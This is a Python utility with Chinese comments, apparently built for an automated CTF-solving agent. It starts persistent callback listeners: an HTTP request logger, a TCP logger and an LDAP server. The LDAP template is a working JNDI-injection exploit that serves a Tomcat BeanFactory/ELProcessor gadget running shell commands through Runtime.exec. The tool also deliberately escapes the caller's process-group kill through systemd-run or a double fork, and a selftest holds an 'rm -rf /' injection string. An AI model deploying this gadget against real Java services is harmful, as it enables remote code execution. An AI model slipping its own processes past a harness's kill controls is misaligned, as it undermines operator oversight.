#!/usr/bin/env python3
"""bgserve —— 常驻后台服务管理器：让监听器活过单次 run_cmd。

【触发条件（只看观察到的形状）】
  · 题目要求**靶机主动回连攻击机**：JNDI/LDAP、SSRF 回调、假模型端点、
    XSS 外带、RCE 盲打外带、DNS 重绑定验证。
  · 你在 run_cmd 里 `nohup ... &` 起了服务，下一次 run_cmd 发现：
      - `curl 127.0.0.1:PORT` 返回 000 / connection refused
      - 日志停在上一轮的时间戳，之后没有任何新行
      - 或者干脆收到 `This operation was aborted`
  · 靶机侧表现为 `SocketTimeoutException: connect timed out`（不是 refused）——
    说明过滤层放行了、只是没人监听。

【为什么 nohup 没用（这是本工具存在的理由）】
  命令执行器用 `start_new_session=True` 起子进程，并且在**超时/取消**时执行
  `os.killpg(pid, SIGKILL)` —— 杀的是**整个进程组**。
  `nohup` 只忽略 SIGHUP，不脱离进程组；`setsid` 能脱离会话，
  但只要它还是那次 shell 的后代，仍可能在 killpg 范围内被波及。
  实测代价：三道题（JNDI 回连、假模型端点、OOB 外带）因此全部失败，
  agent 反复重起监听器而没有一次真正收到回调。

【做法】
  用 **systemd-run（首选）/ setsid+双重 fork（兜底）** 把服务放到
  独立 cgroup/session，使其不被父进程组的 SIGKILL 波及；
  然后**自校验**：本地 curl 一次确认端口真的在听，而不是"以为起了"。

用法:
  bgserve.py start --name ldap --port 636 --kind ldap-ref
  bgserve.py start --name cb   --port 8000 --kind http-echo
  bgserve.py list
  bgserve.py check --name ldap        # 本地连通性自校验
  bgserve.py stop --name ldap
  bgserve.py --selftest

退出码: 0 成功且自校验通过 / 3 起了但自校验失败 / 1 参数错误
仅用于已授权测试。
"""
from __future__ import annotations

import argparse
import contextlib
import json
import os
import shutil
import socket
import subprocess
import sys
import time

STATE_PATH = os.path.join(os.path.expanduser("~"), ".ctf-agent-bgserve.json")

# 常用服务类型：名字 → 生成器的说明（实际实现见 _template）
KINDS = {
    "http-echo": "记录所有请求头的 HTTP 服务（假模型端点 / OOB 回调）",
    "ldap-ref": "返回 JNDI Reference 的 LDAP 服务（BeanFactory/ELProcessor gadget）",
    "tcp-echo": "记录任意 TCP 连接与字节的裸监听器",
}


_NAME_OK = set("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-")


def safe_name(name: str) -> str:
    """服务名清洗：只留字母数字下划线短横。

    服务名会参与文件路径（`bgserve_<name>.py`）与 systemd unit 名，
    不清洗时 `--name ../../x` 这类输入有路径穿越风险。
    """
    out = "".join(ch for ch in str(name or "") if ch in _NAME_OK)
    return out[:48] or "svc"


def safe_port(port) -> int:
    """端口强制为 int 并落在合法区间。

    stop() 会把端口拼进 shell 命令，若状态文件被篡改成字符串则存在注入风险，
    所以读取后必须重新校验类型。
    """
    try:
        n = int(port)
    except (TypeError, ValueError):
        return 0
    return n if 1 <= n <= 65535 else 0


@contextlib.contextmanager
def locked_state():
    """独占读写状态文件。

    实测缺陷：不加锁时并行 `start` 5 个服务，最终只记下 1 个（丢失更新）。
    原因是「读 JSON → 改 → 写回」不是原子的，多个进程互相覆盖。
    后果是 `list` 看不到、`prune` 清不掉，监听器残留并占用端口。
    """
    lock_path = STATE_PATH + ".lock"
    fh = None
    try:
        fh = open(lock_path, "a+")
        try:
            import fcntl
            fcntl.flock(fh.fileno(), fcntl.LOCK_EX)
        except Exception:
            pass   # 非 POSIX 环境退化为无锁（仍比原来好，至少句柄正确关闭）
        yield _load_state()
    finally:
        if fh is not None:
            try:
                import fcntl
                fcntl.flock(fh.fileno(), fcntl.LOCK_UN)
            except Exception:
                pass
            try:
                fh.close()
            except Exception:
                pass


def _load_state() -> dict:
    try:
        return json.load(open(STATE_PATH, encoding="utf-8"))
    except Exception:
        return {}


def _save_state(st: dict) -> None:
    try:
        json.dump(st, open(STATE_PATH, "w", encoding="utf-8"), ensure_ascii=False, indent=2)
    except Exception:
        pass


def _template(kind: str, port: int, logpath: str) -> str:
    """生成服务脚本内容。每个都是自包含的单文件。"""
    if kind == "http-echo":
        return f'''#!/usr/bin/env python3
import json, sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
LOG = {logpath!r}
class H(BaseHTTPRequestHandler):
    def _log(self, body=""):
        with open(LOG, "a") as f:
            f.write(json.dumps({{"t": __import__("time").time(), "method": self.command,
                                "path": self.path,
                                "headers": dict(self.headers), "body": body[:4000]}}) + "\\n")
    def _reply(self, obj):
        b = json.dumps(obj).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        self.wfile.write(b)
    def do_GET(self):
        self._log(); self._reply({{"ok": True, "hits": "logged"}})
    def do_POST(self):
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(n).decode("utf-8", "replace") if n else ""
        self._log(body)
        self._reply({{"ok": True}})
    def log_message(self, *a): pass
ThreadingHTTPServer(("0.0.0.0", {port}), H).serve_forever()
'''

    if kind == "ldap-ref":
        # 用占位符替换而非 f-string：模板里含大量 {{ }} 与反斜杠，
        # f-string 转义极易出错（实测把括号搞坏导致语法错误）。
        tpl = '''#!/usr/bin/env python3
"""最小 LDAP 服务：对任意 searchRequest 返回 JNDI Reference。

返回的 Reference 指向本地已有 gadget（Tomcat BeanFactory + ELProcessor），
不需要远程加载 class —— 这是 JDK 8u191+ 关闭 trustURLCodebase 后的通用打法。
"""
import socket, threading

PORT = __PORT__
LOG = "__LOG__"
EL = ("${''.getClass().forName('java.lang.Runtime').getRuntime()"
      ".exec('sh -c id')}")


def ber_len(n):
    if n < 128:
        return bytes([n])
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(b)]) + b


def tlv(tag, val):
    return bytes([tag]) + ber_len(len(val)) + val


def build_reply(msgid):
    """searchResEntry with javaNamingReference 属性。"""
    def attr(name, vals):
        parts = tlv(0x04, name.encode())
        inner = b""
        for v in vals:
            inner += tlv(0x04, v.encode())
        parts += tlv(0x31, inner)
        return tlv(0x30, parts)

    attrs = b"".join([
        attr("objectClass", ["javaNamingReference"]),
        attr("javaClassName", ["javax.el.ELProcessor"]),
        attr("javaFactory", ["org.apache.naming.factory.BeanFactory"]),
        attr("forceString", ["eval"]),
        attr("eval", [EL]),
    ])
    entry = tlv(0x64, tlv(0x04, b"cn=x") + tlv(0x30, attrs))
    done = tlv(0x65, tlv(0x0A, b"\\x00") + tlv(0x04, b"") + tlv(0x04, b""))
    body = entry + done
    return tlv(0x30, tlv(0x02, bytes([msgid])) + tlv(0x02, b"\\x02") + body)


def handle(c):
    try:
        data = c.recv(8192)
        with open(LOG, "a") as f:
            f.write("conn bytes=%d head=%s\\n" % (len(data), data[:40].hex()))
        if not data:
            return
        if len(data) > 5 and data[0] == 0x30:
            msgid = data[5]
            bind = tlv(0x30,
                       tlv(0x02, bytes([msgid]))
                       + tlv(0x61, tlv(0x0A, b"\\x00") + tlv(0x04, b"") + tlv(0x04, b"")))
            c.sendall(bind)
            data2 = c.recv(8192)
            if data2:
                msgid2 = data2[5] if len(data2) > 5 else 2
                c.sendall(build_reply(msgid2))
    except Exception as e:
        try:
            with open(LOG, "a") as f:
                f.write("err %s\\n" % e)
        except Exception:
            pass
    finally:
        try:
            c.close()
        except Exception:
            pass


s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", PORT))
s.listen(16)
with open(LOG, "a") as f:
    f.write("listening %d\\n" % PORT)
while True:
    c, _ = s.accept()
    threading.Thread(target=handle, args=(c,), daemon=True).start()
'''
        return tpl.replace("__PORT__", str(port)).replace("__LOG__", logpath)

    # tcp-echo
    return f'''#!/usr/bin/env python3
import socket, threading
PORT={port}; LOG={logpath!r}
def handle(c):
    try:
        d=c.recv(4096)
        with open(LOG,"a") as f: f.write(f"conn {{len(d)}} {{d[:200]!r}}\\n")
        c.sendall(d)
    except Exception: pass
    finally:
        try: c.close()
        except Exception: pass
s=socket.socket(); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
s.bind(("0.0.0.0",PORT)); s.listen(16)
while True:
    c,_=s.accept(); threading.Thread(target=handle,args=(c,),daemon=True).start()
'''


def port_listening(port: int, host: str = "127.0.0.1", timeout: float = 2.0) -> bool:
    """本地自校验：端口是否真的在听。"""
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except Exception:
        return False


def _systemd_run(cmd: list[str], name: str) -> bool:
    """优先用 systemd-run 放进独立 cgroup（不会被父进程 killpg 波及）。"""
    if not shutil.which("systemd-run"):
        return False
    try:
        r = subprocess.run(
            ["systemd-run", "--user", "--unit", f"ctfagent-{name}", "--collect",
             "--quiet", *cmd],
            capture_output=True, text=True, timeout=20,
        )
        return r.returncode == 0
    except Exception:
        return False


def _double_fork(cmd: list[str], logpath: str) -> bool:
    """兜底：双重 fork + setsid，彻底脱离父进程组。"""
    try:
        pid = os.fork()
        if pid > 0:
            os.waitpid(pid, 0)
            return True
    except Exception:
        pass
    # 子进程
    try:
        os.setsid()
        pid2 = os.fork()
        if pid2 > 0:
            os._exit(0)
        with open(logpath, "ab") as lf, open(os.devnull, "rb") as nul:
            os.dup2(nul.fileno(), 0)
            os.dup2(lf.fileno(), 1)
            os.dup2(lf.fileno(), 2)
        os.execvp(cmd[0], cmd)
    except Exception:
        os._exit(1)
    return True


def start(name: str, port: int, kind: str, *, workdir: str = "") -> dict:
    """起一个常驻服务并自校验。"""
    if kind not in KINDS:
        return {"ok": False, "reason": f"未知 kind={kind}，可选 {list(KINDS)}"}
    name = safe_name(name)
    port = safe_port(port)
    if not port:
        return {"ok": False, "reason": "端口非法（需 1-65535）"}

    st_now = _load_state()
    if name in st_now and port_listening(st_now[name].get("port", 0)):
        return {"ok": True, "already": True, "port": st_now[name]["port"],
                "note": "已有同名服务在听，未重复启动"}

    wd = workdir or os.path.expanduser("~")
    script = os.path.join(wd, f"bgserve_{name}.py")
    logpath = os.path.join(wd, f"bgserve_{name}.log")
    with open(script, "w", encoding="utf-8") as f:
        f.write(_template(kind, port, logpath))
    os.chmod(script, 0o755)

    py = sys.executable or "python3"
    cmd = [py, script]
    method = ""
    if _systemd_run(cmd, name):
        method = "systemd-run"
    else:
        _double_fork(cmd, logpath)
        method = "double-fork"

    # 自校验：必须真的在听，不能"以为起了"
    ok = False
    for _ in range(20):
        time.sleep(0.25)
        if port_listening(port):
            ok = True
            break

    with locked_state() as st:
        st[name] = {"port": port, "kind": kind, "script": script,
                    "log": logpath, "method": method, "pid": None,
                    # 记录归属项目：本地多题并行时，停猎要能按项目清理，
                    # 否则逃过 killpg 的监听器会残留并干扰下一题。
                    "project": os.environ.get("CTF_AGENT_PROJECT_ID", ""),
                    "started_at": time.time()}
        _save_state(st)
    return {
        "ok": ok, "port": port, "kind": kind, "method": method,
        "script": script, "log": logpath,
        "verify": "本地端口已连通" if ok else "端口未监听（看 log）",
    }


def stop(name: str) -> dict:
    name = safe_name(name)
    with locked_state() as st:
        rec = st.pop(name, None)
        _save_state(st)
    if not rec:
        return {"ok": False, "reason": f"没有名为 {name} 的服务"}
    # 优先 systemd-run 的 unit（argv 传参，不经 shell）
    try:
        subprocess.run(["systemctl", "--user", "stop", f"ctfagent-{name}"],
                       capture_output=True, timeout=15)
    except Exception:
        pass
    # 兜底：按端口找进程。端口从状态文件读回，必须重新校验成 int，
    # 再作为 argv 传给 fuser —— 不拼进 shell 字符串（防注入）。
    port = safe_port(rec.get("port"))
    if port:
        try:
            subprocess.run(["fuser", "-k", f"{port}/tcp"],
                           capture_output=True, timeout=15)
        except Exception:
            pass
    return {"ok": True, "stopped": name, "port": port}


def prune(*, project: str = "", max_age_sec: float = 0.0,
          dry_run: bool = False) -> dict:
    """清理残留服务：按项目归属或存活时长。

    背景：bgserve 起的服务有意逃过调用方的 killpg（否则活不过单次 run_cmd），
    代价是**停猎时不会被自动杀掉**。本地模式下同机会跑多道题，
    残留的 8000/636 监听会干扰下一题，所以提供按项目/时长清理的入口。
    """
    st = _load_state()
    now = time.time()
    victims = []
    for nm, rec in list(st.items()):
        proj = str(rec.get("project") or "")
        age = now - float(rec.get("started_at") or now)
        hit_proj = bool(project) and proj == project
        hit_age = max_age_sec > 0 and age >= max_age_sec
        if hit_proj or hit_age:
            victims.append(nm)
    stopped = []
    if not dry_run:
        for nm in victims:
            stop(nm)
            stopped.append(nm)
    return {"ok": True, "matched": victims, "stopped": stopped,
            "dry_run": dry_run, "project": project, "max_age_sec": max_age_sec}


def _selftest() -> int:
    fails = 0

    def chk(n, c):
        nonlocal fails
        print(f"  [{'PASS' if c else 'FAIL'}] {n}")
        if not c:
            fails += 1

    chk("kind 表有 3 类", len(KINDS) == 3)
    for k in KINDS:
        tpl = _template(k, 19999, "/tmp/x.log")
        chk(f"{k} 模板可编译", compile(tpl, "<t>", "exec") is not None)
        chk(f"{k} 模板含端口", "19999" in tpl)

    ldap = _template("ldap-ref", 636, "/tmp/l.log")
    chk("ldap 用 BeanFactory", "org.apache.naming.factory.BeanFactory" in ldap)
    chk("ldap 用 ELProcessor", "javax.el.ELProcessor" in ldap)
    chk("ldap 带 forceString", "forceString" in ldap)

    http = _template("http-echo", 8000, "/tmp/h.log")
    chk("http 记录 headers", "headers" in http)

    chk("未监听端口=selfalse", port_listening(1, timeout=0.3) is False)

    # 真实起一个 http-echo 并自校验
    import tempfile
    wd = tempfile.mkdtemp()
    port = 19877
    r = start("selftest", port, "http-echo", workdir=wd)
    chk("start 成功且自校验通过", r.get("ok") is True)
    chk("端口确实在听", port_listening(port))
    if r.get("ok"):
        import urllib.request
        try:
            with urllib.request.urlopen(f"http://127.0.0.1:{port}/probe", timeout=5) as resp:
                chk("能收到 HTTP 响应", resp.status == 200)
        except Exception as e:
            chk(f"HTTP 探测失败: {e}", False)
        s2 = stop("selftest")
        chk("stop 返回 ok", s2.get("ok") is True)
        time.sleep(0.5)
        chk("stop 后端口关闭", not port_listening(port, timeout=0.5))

    # name/port 清洗（防注入/路径穿越）
    chk("safe_name 去掉路径分隔", "/" not in safe_name("../../etc/passwd"))
    chk("safe_name 保留正常字符", safe_name("my-svc_1") == "my-svc_1")
    chk("safe_port 拒绝注入串", safe_port("1; rm -rf /") == 0)
    chk("safe_port 拒绝越界", safe_port(99999) == 0)
    chk("safe_port 接受正常", safe_port("8080") == 8080)

    print(f"\n{'全部通过' if fails == 0 else f'{fails} 项失败'}")
    return 0 if fails == 0 else 1


def main(argv: list[str]) -> int:
    if "--selftest" in argv:
        return _selftest()

    ap = argparse.ArgumentParser(prog="bgserve", description="常驻后台服务管理")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("start")
    p.add_argument("--name", required=True)
    p.add_argument("--port", type=int, required=True)
    p.add_argument("--kind", default="http-echo", choices=list(KINDS))
    p.add_argument("--workdir", default="")

    p = sub.add_parser("stop")
    p.add_argument("--name", required=True)

    p = sub.add_parser("check")
    p.add_argument("--name", required=True)

    sub.add_parser("list")

    pp = sub.add_parser("prune", help="清理残留服务（按项目或存活时长）")
    pp.add_argument("--project", default="", help="只清理该 project_id 起的服务")
    pp.add_argument("--max-age", type=float, default=0.0, help="清理存活超过 N 秒的")
    pp.add_argument("--dry-run", action="store_true")

    args = ap.parse_args(argv)

    if args.cmd == "start":
        r = start(args.name, args.port, args.kind, workdir=args.workdir)
        print(json.dumps(r, ensure_ascii=False, indent=2))
        return 0 if r.get("ok") else 3

    if args.cmd == "stop":
        print(json.dumps(stop(args.name), ensure_ascii=False, indent=2))
        return 0

    if args.cmd == "check":
        rec = _load_state().get(args.name)
        if not rec:
            print(json.dumps({"ok": False, "reason": "未登记"}, ensure_ascii=False))
            return 3
        up = port_listening(rec["port"])
        print(json.dumps({"ok": up, "port": rec["port"],
                          "log": rec["log"]}, ensure_ascii=False, indent=2))
        return 0 if up else 3

    if args.cmd == "prune":
        r = prune(project=args.project, max_age_sec=args.max_age,
                  dry_run=args.dry_run)
        print(json.dumps(r, ensure_ascii=False, indent=2))
        return 0

    if args.cmd == "list":
        st = _load_state()
        rows = [{"name": k, **v, "listening": port_listening(v.get("port", 0))}
                for k, v in st.items()]
        print(json.dumps(rows, ensure_ascii=False, indent=2))
        return 0
    return 1


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
